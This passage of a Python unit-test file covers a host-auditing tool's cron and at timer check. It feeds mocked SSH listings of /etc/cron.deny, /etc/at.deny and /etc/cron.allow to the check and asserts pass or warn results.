        from auditless.checks import check_cron_and_timers

        ssh = self._session(
            self._STAGE1_CLEAN,
            self._probe(
                [
                    "-rw------- 1 root root 0 Jan 1 2020 /etc/cron.deny",
                    "-rw------- 1 root root 0 Jan 1 2020 /etc/at.deny",
                ]
            ),
        )
        result = check_cron_and_timers(ssh)
        assert result.status == "pass"

    def test_stage1_warn_preserved(self):
        """Busy user crontab still warns (stage 1 unchanged)."""
        from auditless.checks import check_cron_and_timers

        ssh = self._session(
            "2\n3\n1\n5\n12\n",
            self._probe(["-rw------- 1 root root 6 Jan 1 2020 /etc/cron.allow"]),
        )
        result = check_cron_and_timers(ssh)
        assert result.status == "warn"
